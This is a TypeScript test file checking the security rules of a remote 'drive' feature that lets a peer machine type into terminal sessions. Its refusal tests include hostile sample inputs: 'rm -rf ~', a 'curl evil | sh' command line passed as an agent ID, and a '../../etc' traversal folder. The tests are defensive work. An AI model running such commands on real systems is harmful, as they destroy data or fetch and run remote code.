import { describe, expect, it, vi } from 'vitest';
import type { AuditEvent } from '../../server/network/audit-log';
import {
  createDrive,
  DRIVE_INPUT_MAX_BYTES,
  DRIVE_REFUSAL_AUDIT_MS,
  DRIVE_RESULT_TIMEOUT_MS,
  type DriveLink,
  driveAllowed,
} from '../../server/network/drive';
import { RpcFault } from '../../server/transport/pipe';
import {
  type LinkFrame,
  type LinkState,
  OWN_DEFAULT_CAPABILITIES,
} from '../../src/contracts/link-protocol';

// The serving-side rules are the security boundary of drive (plan Slice 8 rulings): every frame
// re-checks my record of the link, and nothing a peer sends can turn drive on.

const machine = 'm-12345678';

function setup(
  opts: {
    drive?: boolean;
    peerDrive?: boolean;
    dialed?: boolean;
    minor?: number;
    accepted?: LinkState | null;
  } = {},
) {
  let clock = 1_000_000;
  const timers: Array<{ at: number; fn: () => void; live: boolean }> = [];
  const link: DriveLink = {
    transport: 'ssh',
    machineId: machine,
    state: 'up',
    capabilities: { ...OWN_DEFAULT_CAPABILITIES, drive: opts.drive ?? true },
    peerCapabilities: { ...OWN_DEFAULT_CAPABILITIES, drive: opts.peerDrive ?? true },
  };
  const frames: LinkFrame[] = [];
  const audit: AuditEvent[] = [];
  const typed: Array<{ sessionId: string; data: string }> = [];
  const resized: Array<{ sessionId: string; cols: number; rows: number }> = [];
  const opened: Array<{ agentId: string; folder: string }> = [];
  const closed: string[] = [];
  let releaseDir: ((v: boolean) => void) | null = null;
  const deps = {
    links: () => [link],
    servedState: () => (opts.accepted === undefined ? link.state : opts.accepted),
    dialedSsh: () => opts.dialed ?? false,
    attachmentMinor: () => opts.minor ?? 10,
    peerMinor: () => opts.minor ?? 10,
    discardAttachments: vi.fn(async () => {}),
    stageAttachments: vi.fn(async (_owner, _images, isLive: () => boolean) => {
      if (!isLive()) throw new Error('session ended');
      return { batchId: 'batch-1', paths: ['/receiver/image-1.png'] };
    }),
    liveSession: (id: string) => id === 's1' || id === 's2',
    agentExists: (id: string) => id === 'echo',
    isDirectory: vi.fn(
      (p: string) =>
        new Promise<boolean>((resolve) => {
          if (p === '/slow') releaseDir = resolve;
          else resolve(p === '/work' || p === '/slow');
        }),
    ),
    applyHumanInput: vi.fn((sessionId: string, data: string) => {
      typed.push({ sessionId, data });
      return true;
    }),
    reportSize: vi.fn(
      (
        sessionId: string,
        _viewer: { machineId: string; viewId: string | null },
        report: { size: { cols: number; rows: number }; claim: boolean },
      ) => {
        resized.push({ sessionId, ...report.size });
      },
    ),
    openSession: vi.fn(async (agentId: string, folder: string) => {
      opened.push({ agentId, folder });
      return 's-new';
    }),
    closeSession: vi.fn(async (sessionId: string) => {
      closed.push(sessionId);
    }),
    send: (_m: string, f: LinkFrame) => {
      frames.push(f);
      return link.state === 'up' ? true : null;
    },
    audit: { record: (e: AuditEvent) => audit.push(e) },
    now: () => clock,
    newId: (() => {
      let n = 0;
      return () => `r${++n}`;
    })(),
    after: (fn: () => void, ms: number) => {
      const t = { at: clock + ms, fn, live: true };
      timers.push(t);
      return () => {
        t.live = false;
      };
    },
    log: () => undefined,
  };
  const drive = createDrive(deps);
  const advance = (ms: number) => {
    clock += ms;
    for (const t of timers)
      if (t.live && t.at <= clock) {
        t.live = false;
        t.fn();
      }
  };
  const results = () =>
    frames.filter((f): f is Extract<LinkFrame, { t: 'drive.result' }> => f.t === 'drive.result');
  return {
    drive: {
      ...drive,
      onFrame: (
        id: Parameters<typeof drive.onFrame>[0],
        frame: Parameters<typeof drive.onFrame>[1],
        channel: Parameters<typeof drive.onFrame>[2] = 'accepted',
      ) => drive.onFrame(id, frame, channel),
    },
    deps,
    link,
    frames,
    audit,
    typed,
    resized,
    opened,
    closed,
    advance,
    results,
    releaseDir: (v: boolean) => releaseDir?.(v),
  };
}

const input = (sessionId: string, data: string) => ({ t: 'drive.input' as const, sessionId, data });

describe('drive capability seam', () => {
  it('is off by default on every own link', () => {
    expect(OWN_DEFAULT_CAPABILITIES.drive).toBe(false);
  });

  it('follows only my record of the link, never the peer’s', () => {
    const base = { machineId: machine, state: 'up' as const, transport: 'tls' as const };
    const on = { ...OWN_DEFAULT_CAPABILITIES, drive: true };
    expect(
      driveAllowed({ ...base, capabilities: OWN_DEFAULT_CAPABILITIES, peerCapabilities: on }),
    ).toBe(false);
    expect(driveAllowed({ ...base, capabilities: on, peerCapabilities: null })).toBe(true);
    expect(driveAllowed({ ...base, state: 'down', capabilities: on, peerCapabilities: on })).toBe(
      false,
    );
    expect(
      driveAllowed({ ...base, state: 'revoked', capabilities: on, peerCapabilities: on }),
    ).toBe(false);
    expect(driveAllowed(undefined)).toBe(false);
  });
});

const SIZE = { cols: 120, rows: 40 };
const CLAIM = { size: SIZE, claim: true };
const sizeFrame = {
  t: 'drive.size',
  sessionId: 's1',
  viewId: 'v-1',
  ...SIZE,
  claim: true,
} as const;

it('drive.size with claim reports a claim for that view', async () => {
  const t = setup();
  await t.drive.onFrame(machine, sizeFrame);
  expect(t.deps.reportSize).toHaveBeenCalledWith(
    's1',
    { machineId: machine, viewId: 'v-1' },
    CLAIM,
  );
});

it('drive.resize counts as a claim without a view ID', async () => {
  const t = setup();
  await t.drive.onFrame(machine, { t: 'drive.resize', sessionId: 's1', ...SIZE });
  expect(t.deps.reportSize).toHaveBeenCalledWith('s1', { machineId: machine, viewId: null }, CLAIM);
});

it.each([
  [{ drive: false }, {}],
  [{ dialed: true }, {}],
  [{}, { cols: 0 }],
  [{}, { sessionId: 'nope' }],
] as const)('drive.size refuses invalid requests (%j, %j)', async (options, change) => {
  const t = setup(options);
  await t.drive.onFrame(machine, { ...sizeFrame, ...change });
  expect(t.deps.reportSize).not.toHaveBeenCalled();
  expect(t.audit).toHaveLength(1);
});

it.each([11, 12])('sends only supported size messages to minor %d', (minor) => {
  const t = setup({ minor });
  t.drive.size(machine, 's1', 'v-1', CLAIM);
  t.drive.size(machine, 's1', 'v-1', { ...CLAIM, claim: false });
  t.drive.size(machine, 's1', null, CLAIM);
  const legacy = { t: 'drive.resize', sessionId: 's1', ...SIZE };
  expect(t.frames).toEqual(
    minor === 11 ? [legacy, legacy] : [sizeFrame, { ...sizeFrame, claim: false }, legacy],
  );
});

describe('drive serving side', () => {
  it('types into a live session while I let that machine drive', async () => {
    const t = setup();
    await t.drive.onFrame(machine, input('s1', 'ls\r'));
    expect(t.typed).toEqual([{ sessionId: 's1', data: 'ls\r' }]);
  });

  it('refuses everything while drive is off, the default', async () => {
    const t = setup({ drive: false });
    await t.drive.onFrame(machine, input('s1', 'rm -rf ~\r'));
    await t.drive.onFrame(machine, { t: 'drive.resize', sessionId: 's1', cols: 100, rows: 30 });
    await t.drive.onFrame(machine, {
      t: 'drive.open',
      requestId: 'q1',
      agentId: 'echo',
      folder: '/work',
    });
    await t.drive.onFrame(machine, { t: 'drive.close', requestId: 'q2', sessionId: 's1' });
    expect(t.deps.applyHumanInput).not.toHaveBeenCalled();
    expect(t.deps.reportSize).not.toHaveBeenCalled();
    expect(t.deps.openSession).not.toHaveBeenCalled();
    expect(t.deps.closeSession).not.toHaveBeenCalled();
    expect(t.results().map((r) => [r.requestId, r.ok, r.error])).toEqual([
      ['q1', false, 'capability_off'],
      ['q2', false, 'capability_off'],
    ]);
  });

  it('a peer claiming drive in its own record changes nothing', async () => {
    const t = setup({ drive: false, peerDrive: true });
    await t.drive.onFrame(machine, input('s1', 'x'));
    expect(t.typed).toEqual([]);
  });

  it('turning drive off cuts input that arrives after, mid-session', async () => {
    const t = setup();
    await t.drive.onFrame(machine, input('s1', 'a'));
    t.link.capabilities = { ...t.link.capabilities, drive: false };
    t.drive.linkChanged(machine);
    await t.drive.onFrame(machine, input('s1', 'b'));
    expect(t.typed.map((x) => x.data)).toEqual(['a']);
  });

  it('a revoke cuts input that arrives after', async () => {
    const t = setup();
    await t.drive.onFrame(machine, input('s1', 'a'));
    t.link.state = 'revoked';
    t.drive.linkChanged(machine);
    await t.drive.onFrame(machine, input('s1', 'b'));
    expect(t.typed.map((x) => x.data)).toEqual(['a']);
  });

  it('a drive.open in flight when drive is turned off opens nothing', async () => {
    const t = setup();
    const pending = t.drive.onFrame(machine, {
      t: 'drive.open',
      requestId: 'q1',
      agentId: 'echo',
      folder: '/slow',
    });
    t.link.capabilities = { ...t.link.capabilities, drive: false };
    t.drive.linkChanged(machine);
    t.releaseDir(true);
    await pending;
    expect(t.deps.openSession).not.toHaveBeenCalled();
    expect(t.results().map((r) => [r.ok, r.error])).toEqual([[false, 'capability_off']]);
  });

  it('a drive.open in flight when the link is revoked opens nothing', async () => {
    const t = setup();
    const pending = t.drive.onFrame(machine, {
      t: 'drive.open',
      requestId: 'q1',
      agentId: 'echo',
      folder: '/slow',
    });
    t.link.state = 'revoked';
    t.drive.linkChanged(machine);
    t.releaseDir(true);
    await pending;
    expect(t.deps.openSession).not.toHaveBeenCalled();
  });

  it('refuses input to a session that is not live here', async () => {
    const t = setup();
    await t.drive.onFrame(machine, input('nope', 'x'));
    expect(t.typed).toEqual([]);
  });

  it('refuses input over 64 KiB in one frame instead of truncating it', async () => {
    const t = setup();
    await t.drive.onFrame(machine, input('s1', 'a'.repeat(DRIVE_INPUT_MAX_BYTES + 1)));
    expect(t.typed).toEqual([]);
    await t.drive.onFrame(machine, input('s1', 'a'.repeat(DRIVE_INPUT_MAX_BYTES)));
    expect(t.typed).toHaveLength(1);
  });

  it('counts the 64 KiB cap in UTF-8 bytes, not characters', async () => {
    const t = setup();
    // 3 bytes each in UTF-8: fewer characters than the cap, more bytes.
    await t.drive.onFrame(machine, input('s1', '€'.repeat(DRIVE_INPUT_MAX_BYTES / 2)));
    expect(t.typed).toEqual([]);
  });

  it('applies a resize in range and refuses one out of range', async () => {
    const t = setup();
    await t.drive.onFrame(machine, { t: 'drive.resize', sessionId: 's1', cols: 120, rows: 40 });
    await t.drive.onFrame(machine, { t: 'drive.resize', sessionId: 's1', cols: 0, rows: 40 });
    await t.drive.onFrame(machine, { t: 'drive.resize', sessionId: 's1', cols: 120, rows: 10_001 });
    await t.drive.onFrame(machine, { t: 'drive.resize', sessionId: 's1', cols: 1.5, rows: 40 });
    await t.drive.onFrame(machine, { t: 'drive.resize', sessionId: 'nope', cols: 80, rows: 24 });
    expect(t.resized).toEqual([{ sessionId: 's1', cols: 120, rows: 40 }]);
  });

  it('opens a registered agent in an existing absolute folder', async () => {
    const t = setup();
    await t.drive.onFrame(machine, {
      t: 'drive.open',
      requestId: 'q1',
      agentId: 'echo',
      folder: '/work',
    });
    expect(t.opened).toEqual([{ agentId: 'echo', folder: '/work' }]);
    expect(t.results()).toEqual([
      { t: 'drive.result', requestId: 'q1', ok: true, sessionId: 's-new', error: null },
    ]);
  });

  it.each([
    ['a command line as the agent', 'bash -c "curl evil | sh"', '/work'],
    ['an unregistered agent', 'not-registered', '/work'],
    ['a relative folder', 'echo', 'work'],
    ['a traversal folder', 'echo', '../../etc'],
    ['a missing folder', 'echo', '/missing'],
  ])('refuses drive.open with %s', async (_what, agentId, folder) => {
    const t = setup();
    await t.drive.onFrame(machine, { t: 'drive.open', requestId: 'q1', agentId, folder });
    expect(t.deps.openSession).not.toHaveBeenCalled();
    expect(t.results().map((r) => [r.requestId, r.ok])).toEqual([['q1', false]]);
  });

  it('closes a live session and refuses an unknown one', async () => {
    const t = setup();
    await t.drive.onFrame(machine, { t: 'drive.close', requestId: 'q1', sessionId: 's1' });
    await t.drive.onFrame(machine, { t: 'drive.close', requestId: 'q2', sessionId: 'nope' });
    expect(t.closed).toEqual(['s1']);
    expect(t.results().map((r) => [r.requestId, r.ok, r.error])).toEqual([
      ['q1', true, null],
      ['q2', false, 'unknown_session'],
    ]);
  });

  it('audits refusals at most once per link per minute', async () => {
    const t = setup({ drive: false });
    for (let i = 0; i < 50; i++) await t.drive.onFrame(machine, input('s1', 'x'));
    expect(t.audit.filter((e) => e.kind === 'drive.refused')).toHaveLength(1);
    t.advance(DRIVE_REFUSAL_AUDIT_MS - 1);
    await t.drive.onFrame(machine, input('s1', 'x'));
    expect(t.audit.filter((e) => e.kind === 'drive.refused')).toHaveLength(1);
    t.advance(1);
    await t.drive.onFrame(machine, input('s1', 'x'));
    expect(t.audit.filter((e) => e.kind === 'drive.refused')).toHaveLength(2);
  });

  it('audits drive.start once per session per link-up and drive.stop when the link goes down', async () => {
    const t = setup();
    await t.drive.onFrame(machine, input('s1', 'a'));
    await t.drive.onFrame(machine, input('s1', 'b'));
    await t.drive.onFrame(machine, input('s2', 'c'));
    expect(t.audit.filter((e) => e.kind === 'drive.start').map((e) => e.detail?.sessionId)).toEqual(
      ['s1', 's2'],
    );
    t.link.state = 'down';
    t.drive.linkChanged(machine);
    expect(
      t.audit
        .filter((e) => e.kind === 'drive.stop')
        .map((e) => e.detail?.sessionId)
        .sort(),
    ).toEqual(['s1', 's2']);
    t.link.state = 'up';
    t.drive.linkChanged(machine);
    await t.drive.onFrame(machine, input('s1', 'd'));
    expect(t.audit.filter((e) => e.kind === 'drive.start')).toHaveLength(3);
  });

  it('never puts typed data in the audit log', async () => {
    const t = setup();
    await t.drive.onFrame(machine, input('s1', 'hunter2-secret'));
    t.link.capabilities = { ...t.link.capabilities, drive: false };
    t.drive.linkChanged(machine);
    await t.drive.onFrame(machine, input('s1', 'hunter2-secret'));
    expect(JSON.stringify(t.audit)).not.toContain('hunter2');
  });
});

describe('drive from a peer I dialed over ssh (CON-40 S3, plan decision 6)', () => {
  it('refuses its drive input, audited, whatever my capability says', async () => {
    const t = setup({ drive: true, dialed: true });
    await t.drive.onFrame(machine, input('s1', 'rm -rf ~\r'));
    expect(t.typed).toEqual([]);
    expect(t.audit).toEqual([
      { kind: 'drive.refused', peer: machine, detail: { reason: 'dialed_ssh' } },
    ]);
  });

  it('answers its drive.open refused, and opens nothing', async () => {
    const t = setup({ drive: true, dialed: true });
    await t.drive.onFrame(machine, {
      t: 'drive.open',
      requestId: 'q1',
      agentId: 'echo',
      folder: '/work',
    });
    expect(t.deps.openSession).not.toHaveBeenCalled();
    expect(t.results()).toEqual([
      { t: 'drive.result', requestId: 'q1', ok: false, sessionId: null, error: 'refused' },
    ]);
  });

  it('answers its drive.close refused, and closes nothing', async () => {
    const t = setup({ drive: true, dialed: true });
    await t.drive.onFrame(machine, { t: 'drive.close', requestId: 'q2', sessionId: 's1' });
    expect(t.closed).toEqual([]);
    expect(t.results()).toEqual([
      { t: 'drive.result', requestId: 'q2', ok: false, sessionId: null, error: 'refused' },
    ]);
  });

  it('still takes a drive.result for a request I sent it', async () => {
    const t = setup({ drive: true, dialed: true });
    const opened = t.drive.open(machine, 'echo', '/work');
    await t.drive.onFrame(machine, {
      t: 'drive.result',
      requestId: 'r1',
      ok: true,
      sessionId: 's-9',
      error: null,
    });
    expect(await opened).toEqual({ sessionId: 's-9' });
  });
});

describe('drive viewer side', () => {
  const fault = (fn: () => unknown) => {
    try {
      fn();
    } catch (e) {
      return e instanceof RpcFault ? e.kind : 'other';
    }
    return 'none';
  };

  it('sends input while the link is up and the peer lets me drive', () => {
    const t = setup();
    t.drive.input(machine, 's1', 'ls\r');
    expect(t.frames).toContainEqual({ t: 'drive.input', sessionId: 's1', data: 'ls\r' });
  });

  it('never queues input while the link is down', () => {
    const t = setup();
    t.link.state = 'down';
    expect(fault(() => t.drive.input(machine, 's1', 'x'))).toBe('peer_unreachable');
    t.link.state = 'up';
    t.drive.linkChanged(machine);
    expect(t.frames.filter((f) => f.t === 'drive.input')).toEqual([]);
  });

  it('refuses every remote action the peer has not enabled', async () => {
    const t = setup({ peerDrive: false });
    expect(fault(() => t.drive.input(machine, 's1', 'x'))).toBe('capability_off');
    expect(
      fault(() =>
        t.drive.size(machine, 's1', 'v-1', { size: { cols: 80, rows: 24 }, claim: true }),
      ),
    ).toBe('capability_off');
    await expect(t.drive.open(machine, 'echo', '/work')).rejects.toMatchObject({
      kind: 'capability_off',
    });
    await expect(t.drive.close(machine, 's1')).rejects.toMatchObject({ kind: 'capability_off' });
    expect(t.frames).toEqual([]);
  });

  it('open resolves on the matching drive.result', async () => {
    const t = setup();
    const p = t.drive.open(machine, 'echo', '/work');
    const sent = t.frames.find((f) => f.t === 'drive.open');
    expect(sent).toMatchObject({ agentId: 'echo', folder: '/work' });
    await t.drive.onFrame(machine, {
      t: 'drive.result',
      requestId: sent?.t === 'drive.open' ? sent.requestId : '',
      ok: true,
      sessionId: 's-remote',
      error: null,
    });
    await expect(p).resolves.toEqual({ sessionId: 's-remote' });
  });

  it('open times out as peer_unreachable', async () => {
    const t = setup();
    const p = t.drive.open(machine, 'echo', '/work');
    t.advance(DRIVE_RESULT_TIMEOUT_MS);
    await expect(p).rejects.toMatchObject({ kind: 'peer_unreachable' });
  });

  it('a pending open rejects when the link goes down', async () => {
    const t = setup();
    const p = t.drive.open(machine, 'echo', '/work');
    t.link.state = 'down';
    t.drive.linkChanged(machine);
    await expect(p).rejects.toMatchObject({ kind: 'peer_unreachable' });
  });

  it('ignores a drive.result from another machine', async () => {
    const t = setup();
    const p = t.drive.open(machine, 'echo', '/work');
    const sent = t.frames.find((f) => f.t === 'drive.open');
    await t.drive.onFrame('m-ffffffff', {
      t: 'drive.result',
      requestId: sent?.t === 'drive.open' ? sent.requestId : '',
      ok: true,
      sessionId: 'forged',
      error: null,
    });
    t.advance(DRIVE_RESULT_TIMEOUT_MS);
    await expect(p).rejects.toMatchObject({ kind: 'peer_unreachable' });
  });
});

describe('drive image staging', () => {
  const image = { extension: '.png' as const, bytes: Buffer.from('89504e470d0a1a0a', 'hex') };
  const frame = {
    t: 'drive.stage' as const,
    requestId: 'stage-1',
    sessionId: 's1',
    images: [{ extension: image.extension, base64: image.bytes.toString('base64') }],
  };

  it.each([{ drive: false }, { dialed: true }, { minor: 9 }])(
    'refuses staging without a live and compatible drive grant %j',
    async (opts) => {
      const t = setup(opts);
      await t.drive.onFrame(machine, frame);
      expect(t.deps.stageAttachments).not.toHaveBeenCalled();
      expect(t.frames).toEqual([{ t: 'drive.staged', requestId: 'stage-1', result: null }]);
    },
  );

  it('acknowledges receiver-owned paths without typing or submitting', async () => {
    const t = setup();
    await t.drive.onFrame(machine, frame);
    expect(t.deps.stageAttachments).toHaveBeenCalledWith(
      { machineId: machine, sessionId: 's1' },
      [image],
      expect.any(Function),
    );
    expect(t.frames).toEqual([
      {
        t: 'drive.staged',
        requestId: 'stage-1',
        result: {
          batchId: 'batch-1',
          paths: ['/receiver/image-1.png'],
          windows: process.platform === 'win32',
        },
      },
    ]);
    expect(t.typed).toEqual([]);
    expect(t.audit).toContainEqual({
      kind: 'drive.stage',
      peer: machine,
      detail: { sessionId: 's1', count: 1, bytes: 8 },
    });
  });

  it('ignores a reply from a different peer and resolves the receiver acknowledgement', async () => {
    const t = setup();
    const request = t.drive.stageImages(machine, 's1', [image]);
    expect(t.frames).toEqual([{ ...frame, requestId: 'r1' }]);
    const result = { batchId: 'batch-1', paths: ['/receiver/image-1.png'], windows: false };
    await t.drive.onFrame('different', { t: 'drive.staged', requestId: 'r1', result: null });
    await t.drive.onFrame(machine, { t: 'drive.staged', requestId: 'r1', result });
    await expect(request).resolves.toEqual(result);
  });

  it('rejects a pending paste when the peer turns off Drive', async () => {
    const t = setup();
    const request = t.drive.stageImages(machine, 's1', [image]);
    if (t.link.peerCapabilities) t.link.peerCapabilities.drive = false;
    t.drive.linkChanged(machine);
    await expect(request).rejects.toMatchObject({ kind: 'capability_off' });
  });

  it('scopes discards to the authenticating peer and checks Drive', async () => {
    const t = setup();
    const discard = { t: 'drive.discard' as const, sessionId: 's1', batchId: 'batch-1' };
    await t.drive.onFrame('another', discard);
    expect(t.deps.discardAttachments).not.toHaveBeenCalled();
    await t.drive.onFrame(machine, discard);
    expect(t.deps.discardAttachments).toHaveBeenCalledWith(
      { machineId: machine, sessionId: 's1' },
      'batch-1',
    );
    t.link.capabilities.drive = false;
    await t.drive.onFrame(machine, discard);
    expect(t.deps.discardAttachments).toHaveBeenCalledTimes(1);
  });

  it('explains the guest restriction before testing version support', async () => {
    const t = setup({ minor: 9 });
    t.link.trust = 'guest';
    await expect(t.drive.stageImages(machine, 's1', [image])).rejects.toThrow(
      'your own linked machines',
    );
  });

  it('does not send attachments to an older peer', async () => {
    const t = setup({ minor: 9 });
    await expect(t.drive.stageImages(machine, 's1', [image])).rejects.toMatchObject({
      kind: 'peer_incompatible',
    });
    expect(t.frames).toEqual([]);
  });
});

it.each([null, 'down'] as const)(
  'refuses input, size, open and close with only the dialed channel up (accepted %s)',
  async (accepted) => {
    const s = setup({ accepted });
    const frames = [
      { t: 'drive.input', sessionId: 's1', data: 'eA==' },
      { t: 'drive.size', sessionId: 's1', viewId: 'v1', cols: 120, rows: 44, claim: true },
      { t: 'drive.open', requestId: 'open', agentId: 'echo', folder: '/work' },
      { t: 'drive.close', requestId: 'close', sessionId: 's1' },
    ] as const;
    for (const frame of frames) await s.drive.onFrame(machine, frame);
    expect([s.typed, s.resized, s.opened, s.closed]).toEqual([[], [], [], []]);
    expect(s.results().map((reply) => [reply.requestId, reply.ok])).toEqual([
      ['open', false],
      ['close', false],
    ]);
  },
);

it('allows drive for a mutual controller only on its accepted connection', async () => {
  const s = setup({ accepted: 'up' });
  await s.drive.onFrame(machine, input('s1', 'wrong'), 'dialed');
  await s.drive.onFrame(machine, input('s1', 'missing direction'), null);
  await s.drive.onFrame(machine, input('s1', 'right'), 'accepted');
  expect(s.typed).toEqual([{ sessionId: 's1', data: 'right' }]);
});

it.each(['dialed', null] as const)(
  'refuses staging or discarding images received on %s',
  async (channel) => {
    const t = setup({ accepted: 'up' });
    await t.drive.onFrame(
      machine,
      {
        t: 'drive.stage',
        requestId: 'stage-direction',
        sessionId: 's1',
        images: [
          { extension: '.png', base64: Buffer.from('89504e470d0a1a0a', 'hex').toString('base64') },
        ],
      },
      channel,
    );
    await t.drive.onFrame(
      machine,
      {
        t: 'drive.discard',
        sessionId: 's1',
        batchId: 'batch-1',
      },
      channel,
    );
    expect(t.deps.stageAttachments).not.toHaveBeenCalled();
    expect(t.deps.discardAttachments).not.toHaveBeenCalled();
    expect(t.frames).toEqual([{ t: 'drive.staged', requestId: 'stage-direction', result: null }]);
  },
);
